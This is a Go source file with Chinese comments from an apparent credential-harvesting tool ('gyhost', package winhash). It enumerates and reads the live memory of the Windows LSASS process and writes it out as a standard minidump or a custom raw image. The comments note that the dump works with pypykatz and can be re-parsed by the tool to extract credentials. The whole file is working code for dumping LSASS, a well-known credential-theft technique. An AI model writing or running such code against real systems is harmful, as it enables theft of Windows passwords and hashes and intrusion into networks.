//go:build windows

// Windows live 转储：直接把运行中的 LSASS 进程内存转储为本地镜像文件。
//
// 两种格式（按输出文件扩展名自动选择）：
//   - .dmp：标准 minidump（MDMP 头 + SystemInfo + ModuleList + Memory64List +
//     内存数据），可被本工具 `-i` 直接重新分析，也兼容 pypykatz 等工具；
//   - 其他/无扩展名：进程虚拟内存的线性 raw 镜像（虚拟地址空间按已提交段
//     顺序拼接）。raw 镜像不附带页表，重新分析时按「进程镜像」解析
//     （见 dump_raw.go 的 rawProcMem，仍是同一虚拟地址空间，可直接解析）。
package winhash

import (
	"bufio"
	"encoding/binary"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"strings"
	"unsafe"

	"golang.org/x/sys/windows"

	"gyhost/internal/i18n"
	"gyhost/internal/mdmp"
)

// dumpLSASS 转储运行中的 LSASS 进程内存到 outputPath。
//
// 按扩展名选择格式：.dmp → minidump；否则 → 进程 raw 镜像。
// notice 为 nil 时静默（-q）。转储期间实时打印进度到 stderr。
func dumpLSASS(outputPath string, notice io.Writer) error {
	pm, err := openLiveLSASS()
	if err != nil {
		return err
	}
	// liveProc 是 procMem 的唯一具体实现（Windows live），断言失败即内部错误。
	p, ok := pm.(*liveProc)
	if !ok {
		return newErr(i18n.T("winhash.err.live_open"))
	}
	defer p.close()

	// 枚举已提交（MEM_COMMIT）且可读的内存区域（对齐 modules/mem 的 Regions）。
	var regions []memRegion
	var addr uintptr
	const maxAddr = uintptr(1) << 48
	var mbi windows.MemoryBasicInformation
	for addr < maxAddr {
		if err := windows.VirtualQueryEx(p.handle, addr, &mbi, unsafe.Sizeof(mbi)); err != nil {
			break
		}
		base := uint64(mbi.BaseAddress)
		size := uint64(mbi.RegionSize)
		if size == 0 {
			break
		}
		if mbi.State == windows.MEM_COMMIT && mbi.Protect != windows.PAGE_NOACCESS {
			regions = append(regions, memRegion{start: base, size: size})
		}
		next := base + size
		if next <= uint64(addr) {
			break
		}
		addr = uintptr(next)
	}
	if len(regions) == 0 {
		return newErr(i18n.T("winhash.err.dump_no_mem"))
	}

	// 模块表（用于 minidump 的 ModuleList 与 raw 的模块映射）。
	mods := p.modules

	ext := strings.ToLower(filepath.Ext(outputPath))
	if ext == ".dmp" {
		return writeMinidump(outputPath, p, regions, mods, notice)
	}
	return writeRawImage(outputPath, p, regions, mods, notice)
}

// memRegion 一段已提交的进程虚拟内存区域。
type memRegion struct {
	start uint64
	size  uint64
}

// readRegion 读取一段区域（逐页，任一页失败即整段失败，跳过该段）。
func readRegion(p *liveProc, r memRegion) ([]byte, bool) {
	buf := make([]byte, r.size)
	off := 0
	cur := r.start
	for off < len(buf) {
		pageLeft := 4096 - int(cur%4096)
		chunk := pageLeft
		if chunk > len(buf)-off {
			chunk = len(buf) - off
		}
		var read uintptr
		err := windows.ReadProcessMemory(p.handle, uintptr(cur), &buf[off], uintptr(chunk), &read)
		if err != nil || read != uintptr(chunk) {
			return nil, false
		}
		cur += uint64(chunk)
		off += chunk
	}
	return buf, true
}

// writeMinidump 写标准 minidump（MDMP）。内存数据逐段读取，失败的段跳过。
func writeMinidump(path string, p *liveProc, regions []memRegion, mods []mdmp.Module, notice io.Writer) error {
	// 预读所有可读段，统计总字节数。
	type seg struct {
		start uint64
		data  []byte
	}
	segs := make([]seg, 0, len(regions))
	var total uint64
	for _, r := range regions {
		data, ok := readRegion(p, r)
		if !ok {
			continue
		}
		segs = append(segs, seg{start: r.start, data: data})
		total += uint64(len(data))
	}
	if len(segs) == 0 {
		return newErr(i18n.T("winhash.err.dump_no_mem"))
	}

	// ---- 布局规划 ----
	// 头部 32 字节；目录 3 个 stream × 12 字节。
	const (
		headerSize = 32
		dirSize    = 3 * 12
	)
	sysInfoSize := 48
	// ModuleList：4 字节数量 + N×108 + 每个模块名 MINIDUMP_STRING。
	modCount := len(mods)
	modListSize := 4 + modCount*108
	nameRvas := make([]uint32, modCount)
	var namesData []byte
	namesBase := headerSize + dirSize + sysInfoSize + modListSize
	for i, m := range mods {
		utf16 := utf16LE(m.Name)
		nameRvas[i] = uint32(namesBase + len(namesData))
		// MINIDUMP_STRING：Length 是 UTF-16 字节数（不含 NUL）；NUL 仍写入
		// 供兼容解析器，但 mdmp 的 readString 只按 Length 读取，Name 不带 NUL。
		namesData = append(namesData, le32(uint32(len(utf16)))...)
		namesData = append(namesData, utf16...)
		namesData = append(namesData, 0, 0) // UTF-16 结尾 NUL
	}
	// Memory64List：16 字节头 + N×16。
	memListSize := 16 + len(segs)*16
	memDataRva := uint32(namesBase + len(namesData) + memListSize)

	// ---- 组装 ----
	out := make([]byte, 0, int(memDataRva)+int(total))
	out = append(out, 'M', 'D', 'M', 'P')
	out = append(out, le32(0xa793)...)     // version
	out = append(out, le32(3)...)          // stream count
	out = append(out, le32(headerSize)...) // directory rva
	out = append(out, le32(0)...)          // checksum
	out = append(out, le32(0)...)          // timestamp
	out = append(out, le64(0)...)          // flags
	// 目录
	out = append(out, le32(mdmp.StreamTypeSystemInfo)...)
	out = append(out, le32(uint32(sysInfoSize))...)
	out = append(out, le32(uint32(headerSize+dirSize))...)
	out = append(out, le32(mdmp.StreamTypeModuleList)...)
	out = append(out, le32(uint32(modListSize))...)
	out = append(out, le32(uint32(headerSize+dirSize+sysInfoSize))...)
	out = append(out, le32(mdmp.StreamTypeMemory64List)...)
	out = append(out, le32(uint32(memListSize))...)
	out = append(out, le32(uint32(headerSize+dirSize+sysInfoSize+modListSize))...)
	// SystemInfo（MINIDUMP_SYSTEM_INFO = 48 字节）：arch=0x9 AMD64，build 号
	out = append(out, le16(p.arch)...)
	out = append(out, le16(0)...)  // processor level
	out = append(out, le16(0)...)  // processor revision
	out = append(out, 1, 1)        // number of processors, product type
	out = append(out, le32(10)...) // major 10
	out = append(out, le32(0)...)  // minor 0
	out = append(out, le32(p.build)...)
	out = append(out, le32(2)...)          // platform id
	out = append(out, le32(0)...)          // csd version rva
	out = append(out, le16(0)...)          // reserved[0]
	out = append(out, le16(0)...)          // reserved[1]
	out = append(out, le16(0)...)          // reserved[2]
	out = append(out, make([]byte, 14)...) // 补足到 48 字节（union 保留区）
	// ModuleList
	out = append(out, le32(uint32(modCount))...)
	for i, m := range mods {
		out = append(out, le64(m.Base)...)
		out = append(out, le32(m.Size)...)
		out = append(out, le32(0)...) // checksum
		out = append(out, le32(0)...) // timestamp
		out = append(out, le32(nameRvas[i])...)
		out = append(out, make([]byte, 52)...) // VS_FIXEDFILEINFO
		out = append(out, make([]byte, 8)...)  // CvRecord
		out = append(out, make([]byte, 8)...)  // MiscRecord
		out = append(out, make([]byte, 8)...)  // Reserved0
		out = append(out, make([]byte, 8)...)  // Reserved1
	}
	out = append(out, namesData...)
	// Memory64List
	out = append(out, le64(uint64(len(segs)))...)
	out = append(out, le64(uint64(memDataRva))...)
	for _, s := range segs {
		out = append(out, le64(s.start)...)
		out = append(out, le64(uint64(len(s.data)))...)
	}
	// 内存数据
	for _, s := range segs {
		out = append(out, s.data...)
	}

	return writeFile(path, out, notice)
}

// writeRawImage 写进程虚拟内存线性 raw 镜像（带轻量头部：magic + 模块表 + 段表）。
//
// 布局（v2）：9 字节 magic "GYHOSTRAW" + 版本 u32 + 段数 u32 + build u32 +
// 模块数 u32 + M × {base u64, size u64, nameLen u32, name UTF-8} 模块表 +
// N × {start u64, size u64} 段表 + 各段数据连续拼接。rawProcDump 解析时
// 按段表重建虚拟地址映射、按模块表限定签名搜索范围，转储后仍可 `-i`
// 直接重新分析（且不会因全镜像乱命中产生垃圾凭证）。
func writeRawImage(path string, p *liveProc, regions []memRegion, mods []mdmp.Module, notice io.Writer) error {
	type seg struct {
		start uint64
		data  []byte
	}
	segs := make([]seg, 0, len(regions))
	var total uint64
	for _, r := range regions {
		data, ok := readRegion(p, r)
		if !ok {
			continue
		}
		segs = append(segs, seg{start: r.start, data: data})
		total += uint64(len(data))
	}
	if len(segs) == 0 {
		return newErr(i18n.T("winhash.err.dump_no_mem"))
	}

	// 估算头部长度：magic+4×u32 + 模块表 + 段表。
	head := 21 + 4
	for _, m := range mods {
		head += 20 + len(m.Name)
	}
	head += len(segs) * 16
	out := make([]byte, 0, head+int(total))
	out = append(out, []byte(rawDumpMagic)...)
	out = append(out, le32(rawDumpVersion)...)    // 版本（v2 含模块表）
	out = append(out, le32(uint32(len(segs)))...) // 段数
	out = append(out, le32(p.build)...)           // build 号（供模板选择）
	out = append(out, le32(uint32(len(mods)))...) // 模块数
	for _, m := range mods {
		out = append(out, le64(m.Base)...)
		out = append(out, le64(uint64(m.Size))...)
		out = append(out, le32(uint32(len(m.Name)))...)
		out = append(out, []byte(m.Name)...)
	}
	for _, s := range segs {
		out = append(out, le64(s.start)...)
		out = append(out, le64(uint64(len(s.data)))...)
	}
	for _, s := range segs {
		out = append(out, s.data...)
	}
	return writeFile(path, out, notice)
}

// writeFile 把字节写文件并打印大小进度。
func writeFile(path string, data []byte, notice io.Writer) error {
	fh, err := os.Create(path)
	if err != nil {
		return fmt.Errorf("%s: %w", i18n.T("winhash.err.create_out"), err)
	}
	defer fh.Close()
	w := bufio.NewWriter(fh)
	// 大文件分块写，避免一次拷贝。
	const chunkSize = 8 << 20
	for off := 0; off < len(data); off += chunkSize {
		end := off + chunkSize
		if end > len(data) {
			end = len(data)
		}
		if _, err := w.Write(data[off:end]); err != nil {
			return fmt.Errorf("%s: %w", i18n.T("winhash.err.write_out"), err)
		}
		if notice != nil {
			fmt.Fprintf(notice, "[*] %s: %s\r\n",
				i18n.T("winhash.info.dump_progress"),
				humanBytes(uint64(end)))
		}
	}
	if err := w.Flush(); err != nil {
		return fmt.Errorf("%s: %w", i18n.T("winhash.err.write_out"), err)
	}
	return nil
}

// humanBytes 把字节数压缩成易读形式。
func humanBytes(n uint64) string {
	switch {
	case n >= 1<<30:
		return fmt.Sprintf("%.1f GB", float64(n)/(1<<30))
	case n >= 1<<20:
		return fmt.Sprintf("%.1f MB", float64(n)/(1<<20))
	default:
		return fmt.Sprintf("%.0f KB", float64(n)/(1<<10))
	}
}

// le16 / le32 / le64 构造小端字节。
func le16(v uint16) []byte { b := make([]byte, 2); binary.LittleEndian.PutUint16(b, v); return b }
func le32(v uint32) []byte { b := make([]byte, 4); binary.LittleEndian.PutUint32(b, v); return b }
func le64(v uint64) []byte { b := make([]byte, 8); binary.LittleEndian.PutUint64(b, v); return b }
